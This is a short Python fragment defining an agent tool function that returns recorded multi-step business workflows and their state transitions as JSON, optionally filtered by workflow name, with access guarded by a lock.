@function_tool(strict_mode=False)
def list_workflow_states(
    workflow_name: str | None = None,
) -> str:
    """List recorded multi-step business workflows and their sequenced state transitions.

    Args:
        workflow_name: Optional workflow name to filter by. If omitted, returns all workflows.
    """
    with _primitives_lock:
        if workflow_name and workflow_name.strip():
            wf = workflow_name.strip()
            return json.dumps({wf: _workflow_states.get(wf, [])})
        return json.dumps(_workflow_states)
